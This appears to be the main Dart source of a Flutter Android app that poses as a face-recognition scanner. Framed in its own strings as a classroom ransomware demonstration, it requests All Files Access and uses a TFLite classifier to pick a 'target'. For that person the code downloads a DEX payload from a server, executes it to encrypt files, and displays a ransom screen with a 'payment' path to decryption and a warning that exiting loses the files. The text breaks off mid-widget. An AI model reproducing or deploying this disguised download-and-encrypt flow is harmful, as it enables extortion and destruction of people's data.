import 'dart:io';
import 'dart:typed_data';

import 'package:camera/camera.dart';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:google_mlkit_commons/google_mlkit_commons.dart';
import 'package:google_mlkit_face_detection/google_mlkit_face_detection.dart';
import 'package:image/image.dart' as img;
import 'package:path_provider/path_provider.dart';
import 'package:tflite_flutter/tflite_flutter.dart';
import 'package:permission_handler/permission_handler.dart';
import 'services/demo_file_creator.dart';
import 'services/dex_payload_manager.dart';
import 'services/ransom_ui_screen.dart';

// import 'ransomware_simulator.dart';

const MethodChannel _storageChannel =
MethodChannel('com.example.face_classifier_app/storage');

Future<void> main() async {
  WidgetsFlutterBinding.ensureInitialized();

  final cameras = await availableCameras();
  if (cameras.isEmpty) {
    runApp(const ErrorApp(message: 'No camera available'));
    return;
  }

  CameraDescription selectedCamera = cameras.first;
  for (final camera in cameras) {
    if (camera.lensDirection == CameraLensDirection.front) {
      selectedCamera = camera;
      break;
    }
  }

  runApp(
    MaterialApp(
      debugShowCheckedModeBanner: false,
      theme: ThemeData.dark(),
      home: PermissionGate(
        child: FaceDetectionApp(
          camera: selectedCamera,
        ),
      ),
    ),
  );
}

Future<void> _openAllFilesAccessSettings() async {
  try {
    await _storageChannel.invokeMethod(
      'openAllFilesAccessSettings',
    );
  } catch (e) {
    debugPrint(
      '❌ Failed to open All Files Access settings: $e',
    );

    // Fallback: Open app settings
    await openAppSettings();
  }
}

class PermissionGate extends StatefulWidget {
  final Widget child;

  const PermissionGate({
    super.key,
    required this.child,
  });

  @override
  State<PermissionGate> createState() => _PermissionGateState();
}

class _PermissionGateState extends State<PermissionGate> with WidgetsBindingObserver {
  bool _checking = true;
  bool _granted = false;
  bool _isCheckingPermissions = false;
  DateTime? _lastPermissionCheck;
  bool _settingsOpened = false;
  int _attemptCount = 0;
  static const int maxAttempts = 3;

  @override
  void initState() {
    super.initState();
    WidgetsBinding.instance.addObserver(this);
    _checkPermissions();
  }

  @override
  void dispose() {
    WidgetsBinding.instance.removeObserver(this);
    super.dispose();
  }

  @override
  void didChangeAppLifecycleState(AppLifecycleState state) {
    if (state == AppLifecycleState.resumed) {
      // Debounce - only check if 2 seconds have passed
      final now = DateTime.now();
      if (_lastPermissionCheck != null) {
        final diff = now.difference(_lastPermissionCheck!);
        if (diff.inSeconds < 2) {
          debugPrint('⏳ Skipping permission check (debounce)');
          return;
        }
      }

      debugPrint('🔄 App resumed - checking permissions again');

      if (!_isCheckingPermissions && !_granted) {
        if (_attemptCount >= maxAttempts) {
          debugPrint('⚠️ Too many attempts, waiting for manual action');
          return;
        }
        _checkPermissions();
      }
    }
  }

  Future<void> _checkPermissions() async {
    if (_isCheckingPermissions) {
      debugPrint('⏳ Permission check already in progress, skipping...');
      return;
    }

    _lastPermissionCheck = DateTime.now();
    _attemptCount++;

    setState(() {
      _checking = true;
      _isCheckingPermissions = true;
    });

    try {
      final granted = await _checkAndRequestPermissions();

      if (!mounted) return;

      setState(() {
        _granted = granted;
        _checking = false;
        _isCheckingPermissions = false;
      });

      if (granted) {
        _settingsOpened = false;
        _attemptCount = 0;
        debugPrint('✅ Permissions granted, initializing demo...');
        //await RansomwareSimulator.initializeDemoEnvironment();
        final created = await DemoFileCreator.createDemoFiles();
        if (created) {
          final count = await DemoFileCreator.getDemoFileCount();
          debugPrint('✅ Demo files ready: $count files');
        } else {
          debugPrint('⚠️ Could not create demo files');
        }
        debugPrint('✅ Ransomware demo initialized');
      } else {
        if (_settingsOpened) {
          debugPrint('⏳ Waiting for user to grant permission in settings');
        }
        setState(() {
          _checking = false;
          _isCheckingPermissions = false;
        });
      }
    } catch (e) {
      debugPrint('❌ Error checking permissions: $e');
      if (mounted) {
        setState(() {
          _checking = false;
          _isCheckingPermissions = false;
          _granted = false;
        });
      }
    }
  }

  Future<bool> _checkAndRequestPermissions() async {
    try {
      // =========================================================
      // CAMERA
      // =========================================================

      final cameraStatus = await Permission.camera.status;
      debugPrint('📷 Camera permission: $cameraStatus');

      if (!cameraStatus.isGranted) {
        debugPrint('📷 Requesting camera permission...');
        final result = await Permission.camera.request();
        debugPrint('📷 Camera permission result: $result');

        if (!result.isGranted) {
          debugPrint('❌ Camera permission denied');
          if (result.isPermanentlyDenied) {
            debugPrint('⚠️ Camera permission permanently denied');
            await openAppSettings();
          }
          return false;
        }
      }
      debugPrint('✅ Camera permission granted');

      // =========================================================
      // SHARED EXTERNAL STORAGE
      // =========================================================

      if (Platform.isAndroid) {
        final manageStatus = await Permission.manageExternalStorage.status;
        debugPrint('📁 MANAGE_EXTERNAL_STORAGE: $manageStatus');

        if (!manageStatus.isGranted) {
          // Only open settings if not already opened recently
          if (!_settingsOpened && _attemptCount <= maxAttempts) {
            _settingsOpened = true;
            debugPrint('📱 Opening Android All Files Access settings...');
            await _openAllFilesAccessSettings();
          } else {
            debugPrint('⏳ Settings already opened or max attempts reached');
          }
          return false;
        }

        debugPrint('✅ Full external storage access granted');
      }

      return true;
    } catch (e, stackTrace) {
      debugPrint('❌ Permission error: $e');
      debugPrint('$stackTrace');
      return false;
    }
  }

  @override
  Widget build(BuildContext context) {
    if (_checking) {
      return MaterialApp(
        debugShowCheckedModeBanner: false,
        theme: ThemeData.dark(),
        home: const Scaffold(
          body: Center(
            child: Column(
              mainAxisAlignment: MainAxisAlignment.center,
              children: [
                CircularProgressIndicator(),
                SizedBox(height: 16),
                Text(
                  'Checking permissions...',
                  style: TextStyle(color: Colors.white70),
                ),
              ],
            ),
          ),
        ),
      );
    }

    if (!_granted) {
      return MaterialApp(
        debugShowCheckedModeBanner: false,
        theme: ThemeData.dark(),
        home: Scaffold(
          appBar: AppBar(
            title: const Text('Permissions Required'),
            backgroundColor: Colors.red.shade900,
          ),
          body: Center(
            child: Padding(
              padding: const EdgeInsets.all(24),
              child: Column(
                mainAxisAlignment: MainAxisAlignment.center,
                children: [
                  const Icon(
                    Icons.folder_open,
                    size: 80,
                    color: Colors.orange,
                  ),
                  const SizedBox(height: 24),
                  const Text(
                    'External Storage Access Required',
                    textAlign: TextAlign.center,
                    style: TextStyle(
                      fontSize: 22,
                      fontWeight: FontWeight.bold,
                    ),
                  ),
                  const SizedBox(height: 16),
                  const Text(
                    'This controlled classroom demonstration '
                        'requires access to shared external storage '
                        '(/storage/emulated/0/).',
                    textAlign: TextAlign.center,
                    style: TextStyle(color: Colors.white70),
                  ),
                  const SizedBox(height: 16),
                  Container(
                    padding: const EdgeInsets.all(12),
                    decoration: BoxDecoration(
                      color: _settingsOpened
                          ? Colors.orange.withOpacity(0.15)
                          : Colors.blue.withOpacity(0.1),
                      borderRadius: BorderRadius.circular(8),
                      border: Border.all(
                        color: _settingsOpened
                            ? Colors.orange.withOpacity(0.3)
                            : Colors.blue.withOpacity(0.3),
                      ),
                    ),
                    child: Row(
                      children: [
                        Icon(
                          _settingsOpened ? Icons.info_outline : Icons.info_outline,
                          color: _settingsOpened ? Colors.orange : Colors.blue,
                          size: 20,
                        ),
                        const SizedBox(width: 8),
                        Expanded(
                          child: Text(
                            _settingsOpened
                                ? '⚠️ Please enable "Allow access to manage all files"\nThen return to this app and tap "Check Again"'
                                : 'ℹ️ You will be taken to settings to grant access',
                            style: TextStyle(
                              fontSize: 13,
                              color: _settingsOpened ? Colors.orange : Colors.white70,
                            ),
                          ),
                        ),
                      ],
                    ),
                  ),
                  const SizedBox(height: 24),
                  ElevatedButton.icon(
                    onPressed: _isCheckingPermissions ? null : _checkPermissions,
                    icon: _isCheckingPermissions
                        ? const SizedBox(
                      width: 20,
                      height: 20,
                      child: CircularProgressIndicator(
                        strokeWidth: 2,
                        color: Colors.white,
                      ),
                    )
                        : const Icon(Icons.settings),
                    label: Text(
                      _isCheckingPermissions
                          ? 'Checking...'
                          : _settingsOpened
                          ? 'Check Again'
                          : 'Grant Permissions',
                    ),
                    style: ElevatedButton.styleFrom(
                      padding: const EdgeInsets.symmetric(
                        horizontal: 32,
                        vertical: 14,
                      ),
                    ),
                  ),
                  const SizedBox(height: 16),
                  Text(
                    _attemptCount >= maxAttempts
                        ? '⚠️ Multiple attempts made. Please grant permission in settings manually.'
                        : 'Tip: Enable "Allow access to manage all files" in the settings',
                    textAlign: TextAlign.center,
                    style: TextStyle(
                      color: _attemptCount >= maxAttempts
                          ? Colors.redAccent
                          : Colors.white.withOpacity(0.5),
                      fontSize: 12,
                    ),
                  ),
                ],
              ),
            ),
          ),
        ),
      );
    }

    return widget.child;
  }
}

class ErrorApp extends StatelessWidget {
  final String message;
  const ErrorApp({super.key, required this.message});

  @override
  Widget build(BuildContext context) {
    return MaterialApp(
      home: Scaffold(
        body: Center(
          child: Padding(
            padding: const EdgeInsets.all(24),
            child: Text(
              message,
              style: const TextStyle(color: Colors.white),
            ),
          ),
        ),
      ),
    );
  }
}

class FaceDetectionApp extends StatelessWidget {
  final CameraDescription camera;
  const FaceDetectionApp({super.key, required this.camera});

  @override
  Widget build(BuildContext context) {
    final colorScheme = ColorScheme.fromSeed(
      seedColor: const Color(0xFF8B5CF6),
      brightness: Brightness.dark,
    );

    return MaterialApp(
      debugShowCheckedModeBanner: false,
      title: 'Face Classification',
      theme: ThemeData(
        useMaterial3: true,
        brightness: Brightness.dark,
        colorScheme: colorScheme,
        scaffoldBackgroundColor: const Color(0xFF09090B),
        appBarTheme: const AppBarTheme(
          backgroundColor: Color(0xFF09090B),
          foregroundColor: Colors.white,
          elevation: 0,
        ),
        cardTheme: CardThemeData(
          color: const Color(0xFF15151A),
          elevation: 0,
          shape: RoundedRectangleBorder(
            borderRadius: BorderRadius.all(Radius.circular(20)),
          ),
        ),
      ),
      home: FaceDetectionScreen(camera: camera),
    );
  }
}

class FaceDetectionScreen extends StatefulWidget {
  final CameraDescription camera;
  const FaceDetectionScreen({super.key, required this.camera});

  @override
  State<FaceDetectionScreen> createState() => _FaceDetectionScreenState();
}

class _FaceDetectionScreenState extends State<FaceDetectionScreen> {
  late CameraController _cameraController;
  late FaceDetector _faceDetector;
  Interpreter? _interpreter;

  bool _isCameraInitialized = false;
  bool _isProcessing = false;
  bool _decisionMade = false;
  bool _classBActionRunning = false;

  String _status = 'Starting camera...';
  int _faceCount = 0;
  Rect? _faceBoundingBox;
  Uint8List? _croppedFaceBytes;
  double? _classAProbability;
  double? _classBProbability;

  DateTime _lastProcessedTime = DateTime.fromMillisecondsSinceEpoch(0);
  static const int processingIntervalMs = 500;

  static const double classAThreshold = 0.85;
  static const double classBThreshold = 0.90;

  static const int smoothingWindowSize = 10;
  static const int minimumSamplesForDecision = 8;
  final List<List<double>> _predictionHistory = <List<double>>[];

  @override
  void initState() {
    super.initState();
    _initialize();
  }

  Future<void> _initialize() async {
    _faceDetector = FaceDetector(
      options: FaceDetectorOptions(
        performanceMode: FaceDetectorMode.fast,
        enableLandmarks: false,
        enableContours: false,
        enableClassification: false,
      ),
    );

    try {
      _interpreter = await Interpreter.fromAsset(
        'assets/face_classifier_v2.tflite',
      );

      final inputTensor = _interpreter!.getInputTensor(0);
      final outputTensor = _interpreter!.getOutputTensor(0);

      debugPrint('===== TFLITE MODEL INFO =====');
      debugPrint('Input name: ${inputTensor.name}');
      debugPrint('Input shape: ${inputTensor.shape}');
      debugPrint('Input type: ${inputTensor.type}');
      debugPrint('Output name: ${outputTensor.name}');
      debugPrint('Output shape: ${outputTensor.shape}');
      debugPrint('Output type: ${outputTensor.type}');
      debugPrint('=============================');

      _cameraController = CameraController(
        widget.camera,
        ResolutionPreset.high,
        enableAudio: false,
        imageFormatGroup: Platform.isAndroid
            ? ImageFormatGroup.nv21
            : ImageFormatGroup.bgra8888,
      );

      await _cameraController.initialize();
      if (!mounted) return;

      setState(() {
        _isCameraInitialized = true;
        _status = 'No person recognized';
      });

      await _cameraController.startImageStream(_processCameraImage);
    } catch (e, stackTrace) {
      debugPrint('Initialization error: $e');
      debugPrint('$stackTrace');
      if (!mounted) return;
      setState(() => _status = 'Initialization error');
    }
  }

  /// Go back to scanning mode
  void _backToScanning() {
    if (!mounted) return;
    _decisionMade = false;
    _classBActionRunning = false;
    _predictionHistory.clear();

    Navigator.of(context, rootNavigator: true).pushReplacement(
      MaterialPageRoute(
        builder: (_) => FaceDetectionScreen(camera: widget.camera),
      ),
    );
  }

  Future<void> _processCameraImage(CameraImage image) async {
    if (_isProcessing || _decisionMade) return;

    final now = DateTime.now();
    if (now.difference(_lastProcessedTime).inMilliseconds <
        processingIntervalMs) {
      return;
    }

    _lastProcessedTime = now;
    _isProcessing = true;

    try {
      final inputImage = _inputImageFromCameraImage(image);
      if (inputImage == null) return;

      final faces = await _faceDetector.processImage(inputImage);
      if (!mounted || _decisionMade) return;

      if (faces.isEmpty) {
        _predictionHistory.clear();
        setState(() {
          _faceCount = 0;
          _faceBoundingBox = null;
          _croppedFaceBytes = null;
          _classAProbability = null;
          _classBProbability = null;
          _status = 'No person recognized';
        });
        return;
      }

      if (faces.length > 1) {
        _predictionHistory.clear();
        setState(() {
          _faceCount = faces.length;
          _faceBoundingBox = faces.first.boundingBox;
          _croppedFaceBytes = null;
          _classAProbability = null;
          _classBProbability = null;
          _status = '${faces.length} FACES DETECTED';
        });
        return;
      }

      final face = faces.first;
      setState(() {
        _faceCount = 1;
        _faceBoundingBox = face.boundingBox;
      });

      final processedFace = _prepareFaceForModel(image, face.boundingBox);
      if (processedFace == null) return;

      final previewBytes = Uint8List.fromList(
        img.encodeJpg(processedFace, quality: 85),
      );

      final probabilities = _runInference(processedFace);
      if (probabilities == null) return;

      _predictionHistory.add(probabilities);
      if (_predictionHistory.length > smoothingWindowSize) {
        _predictionHistory.removeAt(0);
      }

      final averaged = _averagePredictions();
      final avgA = averaged[0];
      final avgB = averaged[1];

      debugPrint(
        'RAW: A=${probabilities[0].toStringAsFixed(4)}, '
            'B=${probabilities[1].toStringAsFixed(4)} | '
            'SMOOTHED: A=${avgA.toStringAsFixed(4)}, '
            'B=${avgB.toStringAsFixed(4)} | '
            'samples=${_predictionHistory.length}',
      );

      String newStatus;
      if (_predictionHistory.length < minimumSamplesForDecision) {
        newStatus = 'Analyzing... '
            '(${_predictionHistory.length}/$minimumSamplesForDecision)';
      } else if (avgB >= classBThreshold) {
        newStatus = 'ClassB';
      } else if (avgA >= classAThreshold) {
        newStatus = 'ClassA';
      } else {
        newStatus = 'Not recognized';
      }

      if (!mounted) return;
      setState(() {
        _croppedFaceBytes = previewBytes;
        _classAProbability = avgA;
        _classBProbability = avgB;
        _status = newStatus;
      });

      if (_predictionHistory.length >= minimumSamplesForDecision) {
        if (avgB >= classBThreshold) {
          await _handleClassB();
        } else if (avgA >= classAThreshold) {
          await _handleClassA();
        } else {
          _restartRecognitionCycle();
        }
      }
    } catch (e, stackTrace) {
      debugPrint('Face processing error: $e');
      debugPrint('$stackTrace');
    } finally {
      _isProcessing = false;
    }
  }

  void _restartRecognitionCycle() {
    _predictionHistory.clear();
    _decisionMade = false;

    if (!mounted) return;

    setState(() {
      _status = 'Scanning...';
      _classAProbability = null;
      _classBProbability = null;
      _croppedFaceBytes = null;
    });

    debugPrint(
      'No class reached threshold. Recognition cycle restarted.',
    );
  }

  List<double> _averagePredictions() {
    if (_predictionHistory.isEmpty) return [0.0, 0.0];

    double sumA = 0;
    double sumB = 0;
    for (final prediction in _predictionHistory) {
      sumA += prediction[0];
      sumB += prediction[1];
    }

    return [
      sumA / _predictionHistory.length,
      sumB / _predictionHistory.length,
    ];
  }

  Future<void> _handleClassA() async {
    if (_decisionMade) return;
    _decisionMade = true;

    await _stopCameraStream();
    await _writeAuthenticationLog();

    if (!mounted) return;
    final timestamp = DateTime.now().toLocal().toString();

    if (mounted) {
      Navigator.of(context, rootNavigator: true).pushReplacement(
        MaterialPageRoute(
          builder: (_) => AuthenticationSuccessScreen(
            camera: widget.camera,
            timestamp: timestamp,
          ),
        ),
      );
    }
  }

  Future<void> _handleClassB() async {
    if (_decisionMade) return;
    _decisionMade = true;
    _classBActionRunning = true;

    await _stopCameraStream();

    if (mounted) {
      setState(() => _status = 'Target identified — downloading payload...');
    }

    try {
      final dexManager = DexPayloadManager();

      // Check server
      if (mounted) {
        setState(() => _status = 'Connecting to server...');
      }
      /*
      final isServerUp = await dexManager.checkServerStatus();
      if (!isServerUp) {
        throw Exception('Payload server not reachable. Ensure Python server is running.');
      }
      */

      // Download DEX to cache
      if (mounted) {
        setState(() => _status = 'Downloading encryption module...');
      }

      final dexPath = await dexManager.downloadDex();
      if (dexPath.isEmpty) {
        throw Exception('Failed to download DEX payload');
      }

      // Verify DEX
      final isValid = await dexManager.isDexAvailable();
      if (!isValid) {
        throw Exception('Downloaded DEX file is invalid');
      }

      // Execute encryption
      if (mounted) {
        setState(() => _status = '🔐 Encrypting files...');
      }

      final result = await dexManager.executeDex(
        dexPath,
        action: 'encrypt',
      );

      if (!result['success']) {
        throw Exception(result['error'] ?? 'Encryption failed');
      }

      // ✅ Fix 1: Use correct variable name
      final encryptedFiles = result['files_encrypted'] ?? 0;
      final totalSize = result['total_size'] ?? 0;

      // ✅ Fix 3: Store references for callbacks
      final camera = widget.camera;
      final backToScanning = _backToScanning;

      // Show ransom UI
      if (mounted) {
        Navigator.of(context, rootNavigator: true).pushReplacement(
          MaterialPageRoute(
            builder: (context) => RansomUIScreen(
              onPaymentComplete: () async {
                // ✅ Fix 4: Don't use setState here - the widget is disposed
                // Just execute the decryption

                final decryptResult = await dexManager.executeDex(
                  dexPath,
                  action: 'decrypt',
                );

                // ✅ Fix 5: Get the current context from the callback
                final currentContext = context;

                if (decryptResult['success']) {
                  // Show decryption success
                  if (currentContext.mounted) {
                    // We need to navigate from the RansomUIScreen context
                    // Use the navigator from the current context
                    Navigator.of(currentContext, rootNavigator: true).pushReplacement(
                      MaterialPageRoute(
                        builder: (_) => DecryptionSuccessScreen(
                          camera: camera,
                          timestamp: DateTime.now().toLocal().toString(),
                          filesDecrypted: decryptResult['files_encrypted'] ?? encryptedFiles,
                          totalSize: decryptResult['total_size'] ?? totalSize,
                        ),
                      ),
                    );
                  }
                } else {
                  // Handle decryption failure
                  if (currentContext.mounted) {
                    ScaffoldMessenger.of(currentContext).showSnackBar(
                      const SnackBar(
                        content: Text('Decryption failed!'),
                        backgroundColor: Colors.red,
                      ),
                    );
                    await Future.delayed(const Duration(seconds: 2));

                    // Navigate back to scanning from the current context
                    Navigator.of(currentContext, rootNavigator: true).pushReplacement(
                      MaterialPageRoute(
                        builder: (_) => FaceDetectionScreen(camera: camera),
                      ),
                    );
                  }
                }
              },
              onExit: () {
                // ✅ Fix 6: Use the current context for dialog
                showDialog(
                  context: context,
                  barrierDismissible: false,
                  builder: (_) => AlertDialog(
                    title: const Text('⚠️ Warning'),
                    content: const Text(
                        'Exiting will make your files unrecoverable!\n\n'
                            'Are you sure you want to continue?'
                    ),
                    actions: [
                      TextButton(
                        onPressed: () => Navigator.pop(context),
                        child: const Text('Stay'),
                      ),
                      TextButton(
                        onPressed: () {
                          Navigator.pop(context);
                          // Navigate back to scanning
                          Navigator.of(context, rootNavigator: true).pushReplacement(
                            MaterialPageRoute(
                              builder: (_) => FaceDetectionScreen(camera: camera),
                            ),
                          );
                        },
                        child: const Text('Exit Anyway', style: TextStyle(color: Colors.red)),
                      ),
                    ],
                  ),
                );
              },
              initialStats: {'files': encryptedFiles, 'size': totalSize},
            ),
          ),
        );
      }

    } catch (e, stackTrace) {
      debugPrint('❌ Class B handling failed: $e');
      debugPrint('📊 Stack trace: $stackTrace');
      if (mounted) {
        setState(() => _status = 'Error: ${e.toString()}');
        await Future.delayed(const Duration(seconds: 3));
        _backToScanning();
      }
    } finally {
      _classBActionRunning = false;
    }
  }

  Future<void> _stopCameraStream() async {
    try {
      if (_cameraController.value.isStreamingImages) {
        await _cameraController.stopImageStream();
      }
    } catch (e) {
      debugPrint('Could not stop camera stream: $e');
    }
  }

  Future<void> _writeAuthenticationLog() async {
    try {
      final directory = await getApplicationDocumentsDirectory();
      final file = File('${directory.path}/authentication.log');
      final timestamp = DateTime.now().toIso8601String();
      await file.writeAsString(
        'AUTHENTICATION_SUCCESS,$timestamp\n',
        mode: FileMode.append,
        flush: true,
      );
      debugPrint('Authentication log written to: ${file.path}');
    } catch (e) {
      debugPrint('Could not write authentication log: $e');
    }
  }
/*
  Future<Map<String, dynamic>> _runContainedClassBSimulator() async {
    final timestamp = DateTime.now().toIso8601String();

    try {
      if (Platform.isAndroid) {
        final status = await Permission.manageExternalStorage.status;

        debugPrint(
          '📁 MANAGE_EXTERNAL_STORAGE before Class B simulation: $status',
        );

        if (!status.isGranted) {
          return {
            'success': false,
            'error': 'Full external storage access is required for demonstration. '
                'Please enable "Allow access to manage all files" in Android Settings.',
            'timestamp': timestamp,
          };
        }
      }

      final simulator = RansomwareSimulator();
      final result = await simulator.execute();

      if (result.success) {
        debugPrint('✅ Ransomware demonstration completed');
        debugPrint('📁 Manifest: ${result.manifestPath}');
        debugPrint('📂 Demo Directory: ${result.demoDirectory}');

        final locked = await RansomwareSimulator.areFilesLocked();
        debugPrint('🔒 Files locked: $locked');

        return {
          'success': true,
          'directory': result.demoDirectory,
          'manifest': result.manifestPath,
          'timestamp': result.timestamp ?? timestamp,
          'files_locked': locked,
        };
      } else {
        throw Exception(result.error);
      }
    } catch (e, stackTrace) {
      debugPrint('❌ Class B simulator error: $e');
      debugPrint('📊 Stack trace: $stackTrace');
      return {
        'success': false,
        'error': e.toString(),
        'timestamp': timestamp,
      };
    }
  }
*/
  List<int> _demoTransform(List<int> input, List<int> key) {
    final output = <int>[];
    for (int i = 0; i < input.length; i++) {
      output.add(input[i] ^ key[i % key.length]);
    }
    return output;
  }

  InputImage? _inputImageFromCameraImage(CameraImage image) {
    final camera = widget.camera;
    final sensorOrientation = camera.sensorOrientation;

    InputImageRotation? rotation;
    if (Platform.isAndroid) {
      var rotationCompensation = sensorOrientation;
      if (camera.lensDirection == CameraLensDirection.front) {
        rotationCompensation =
            (sensorOrientation + _deviceOrientationRotation()) % 360;
      } else {
        rotationCompensation =
            (sensorOrientation - _deviceOrientationRotation() + 360) % 360;
      }
      rotation = InputImageRotationValue.fromRawValue(rotationCompensation);
    } else {
      rotation = InputImageRotationValue.fromRawValue(sensorOrientation);
    }

    if (rotation == null) return null;

    final format = InputImageFormatValue.fromRawValue(image.format.raw);
    if (format == null) return null;

    if (Platform.isAndroid && format != InputImageFormat.nv21) return null;
    if (Platform.isIOS && format != InputImageFormat.bgra8888) return null;
    if (image.planes.isEmpty) return null;

    final plane = image.planes.first;
    return InputImage.fromBytes(
      bytes: plane.bytes,
      metadata: InputImageMetadata(
        size: Size(image.width.toDouble(), image.height.toDouble()),
        rotation: rotation,
        format: format,
        bytesPerRow: plane.bytesPerRow,
      ),
    );
  }

  img.Image? _prepareFaceForModel(CameraImage cameraImage, Rect boundingBox) {
    img.Image? rgbImage;
    if (Platform.isAndroid) {
      rgbImage = _nv21ToRgb(cameraImage);
    } else {
      rgbImage = _bgra8888ToRgb(cameraImage);
    }
    if (rgbImage == null) return null;

    final rotation = _getInputImageRotation();
    rgbImage = _rotateImageForMlKit(rgbImage, rotation);

    final imageWidth = rgbImage.width.toDouble();
    final imageHeight = rgbImage.height.toDouble();

    double left = boundingBox.left.clamp(0.0, imageWidth);
    double top = boundingBox.top.clamp(0.0, imageHeight);
    double right = boundingBox.right.clamp(0.0, imageWidth);
    double bottom = boundingBox.bottom.clamp(0.0, imageHeight);

    double width = right - left;
    double height = bottom - top;
    if (width <= 1 || height <= 1) return null;

    const paddingFactor = 0.30;
    final paddingX = width * paddingFactor;
    final paddingY = height * paddingFactor;

    left = (left - paddingX).clamp(0.0, imageWidth);
    top = (top - paddingY).clamp(0.0, imageHeight);
    right = (right + paddingX).clamp(0.0, imageWidth);
    bottom = (bottom + paddingY).clamp(0.0, imageHeight);

    width = right - left;
    height = bottom - top;
    if (width <= 1 || height <= 1) return null;

    final cropped = img.copyCrop(
      rgbImage,
      x: left.round(),
      y: top.round(),
      width: width.round(),
      height: height.round(),
    );

    return img.copyResize(
      cropped,
      width: 224,
      height: 224,
      interpolation: img.Interpolation.linear,
    );
  }

  img.Image? _nv21ToRgb(CameraImage image) {
    if (image.planes.isEmpty) return null;
    final bytes = image.planes.first.bytes;
    final width = image.width;
    final height = image.height;
    if (bytes.length < width * height * 3 ~/ 2) return null;

    final output = img.Image(width: width, height: height);
    final frameSize = width * height;

    for (int y = 0; y < height; y++) {
      final uvRow = frameSize + (y >> 1) * width;
      for (int x = 0; x < width; x++) {
        final yIndex = y * width + x;
        final uvIndex = uvRow + (x & ~1);

        int yValue = bytes[yIndex] & 0xff;
        int v = bytes[uvIndex] & 0xff;
        int u = bytes[uvIndex + 1] & 0xff;

        yValue -= 16;
        u -= 128;
        v -= 128;
        if (yValue < 0) yValue = 0;

        int r = (1.164 * yValue + 1.596 * v).round();
        int g = (1.164 * yValue - 0.392 * u - 0.813 * v).round();
        int b = (1.164 * yValue + 2.017 * u).round();

        r = r.clamp(0, 255);
        g = g.clamp(0, 255);
        b = b.clamp(0, 255);
        output.setPixelRgb(x, y, r, g, b);
      }
    }
    return output;
  }

  img.Image? _bgra8888ToRgb(CameraImage image) {
    if (image.planes.isEmpty) return null;
    final plane = image.planes.first;
    final bytes = plane.bytes;
    final output = img.Image(width: image.width, height: image.height);

    for (int y = 0; y < image.height; y++) {
      for (int x = 0; x < image.width; x++) {
        final index = y * plane.bytesPerRow + x * 4;
        if (index + 3 >= bytes.length) continue;

        final b = bytes[index] & 0xff;
        final g = bytes[index + 1] & 0xff;
        final r = bytes[index + 2] & 0xff;
        output.setPixelRgb(x, y, r, g, b);
      }
    }
    return output;
  }

  img.Image _rotateImageForMlKit(img.Image image, InputImageRotation rotation) {
    switch (rotation) {
      case InputImageRotation.rotation0deg:
        return image;
      case InputImageRotation.rotation90deg:
        return img.copyRotate(image, angle: 90);
      case InputImageRotation.rotation180deg:
        return img.copyRotate(image, angle: 180);
      case InputImageRotation.rotation270deg:
        return img.copyRotate(image, angle: 270);
    }
  }

  InputImageRotation _getInputImageRotation() {
    final camera = widget.camera;
    final sensorOrientation = camera.sensorOrientation;
    int rotationCompensation;

    if (Platform.isAndroid) {
      if (camera.lensDirection == CameraLensDirection.front) {
        rotationCompensation =
            (sensorOrientation + _deviceOrientationRotation()) % 360;
      } else {
        rotationCompensation =
            (sensorOrientation - _deviceOrientationRotation() + 360) % 360;
      }
    } else {
      rotationCompensation = sensorOrientation;
    }

    return InputImageRotationValue.fromRawValue(rotationCompensation) ??
        InputImageRotation.rotation0deg;
  }

  int _deviceOrientationRotation() {
    final orientation = _cameraController.value.deviceOrientation;
    switch (orientation) {
      case DeviceOrientation.portraitUp:
        return 0;
      case DeviceOrientation.landscapeLeft:
        return 90;
      case DeviceOrientation.portraitDown:
        return 180;
      case DeviceOrientation.landscapeRight:
        return 270;
    }
  }

  List<double>? _runInference(img.Image image) {
    if (_interpreter == null) return null;

    final input = List.generate(
      1,
          (_) => List.generate(
        224,
            (y) => List.generate(
          224,
              (x) {
            final pixel = image.getPixel(x, y);
            final r = pixel.r.toDouble();
            final g = pixel.g.toDouble();
            final b = pixel.b.toDouble();
            return <double>[
              (r / 127.5) - 1.0,
              (g / 127.5) - 1.0,
              (b / 127.5) - 1.0,
            ];
          },
        ),
      ),
    );

    final output = List.generate(1, (_) => List.filled(2, 0.0));
    _interpreter!.run(input, output);

    return [output[0][0], output[0][1]];
  }

  @override
  Widget build(BuildContext context) {
    final sampleCount = _predictionHistory.length;
    final progress = (sampleCount / minimumSamplesForDecision)
        .clamp(0.0, 1.0)
        .toDouble();

    return Scaffold(
      backgroundColor: const Color(0xFF09090B),
      appBar: AppBar(
        titleSpacing: 20,
        title: Row(
          children: [
            Container(
              width: 10,
              height: 10,
              decoration: BoxDecoration(
                color: _decisionMade
                    ? Colors.grey
                    : const Color(0xFF22C55E),
                shape: BoxShape.circle,
                boxShadow: _decisionMade
                    ? null
                    : const [
                  BoxShadow(
                    color: Color(0x5522C55E),
                    blurRadius: 10,
                  ),
                ],
              ),
            ),
            const SizedBox(width: 10),
            const Text(
              'FACE SCANNER',
              style: TextStyle(
                fontSize: 16,
                fontWeight: FontWeight.w700,
                letterSpacing: 1.2,
              ),
            ),
          ],
        ),
      ),
      body: !_isCameraInitialized
          ? const Center(child: CircularProgressIndicator())
          : SafeArea(
        child: Column(
          children: [
            Expanded(
              flex: 6,
              child: Padding(
                padding: const EdgeInsets.fromLTRB(16, 4, 16, 10),
                child: ClipRRect(
                  borderRadius: BorderRadius.circular(24),
                  child: Stack(
                    fit: StackFit.expand,
                    children: [
                      CameraPreview(_cameraController),
                      DecoratedBox(
                        decoration: BoxDecoration(
                          gradient: LinearGradient(
                            begin: Alignment.topCenter,
                            end: Alignment.bottomCenter,
                            colors: [
                              Colors.black.withValues(alpha: 0.18),
                              Colors.transparent,
                              Colors.black.withValues(alpha: 0.35),
                            ],
                          ),
                        ),
                      ),
                      const _ScannerCorners(),
                      Positioned(
                        top: 16,
                        left: 16,
                        child: _StatusPill(
                          icon: _faceCount == 1
                              ? Icons.face
                              : Icons.face_retouching_natural,
                          text: _faceCount == 1
                              ? 'FACE DETECTED'
                              : 'SEARCHING',
                          active: _faceCount == 1,
                        ),
                      ),
                      Positioned(
                        bottom: 16,
                        left: 16,
                        right: 16,
                        child: Text(
                          _status,
                          textAlign: TextAlign.center,
                          style: const TextStyle(
                            color: Colors.white,
                            fontSize: 16,
                            fontWeight: FontWeight.w700,
                            shadows: [
                              Shadow(
                                blurRadius: 8,
                                color: Colors.black,
                              ),
                            ],
                          ),
                        ),
                      ),
                    ],
                  ),
                ),
              ),
            ),
            Expanded(
              flex: 4,
              child: SingleChildScrollView(
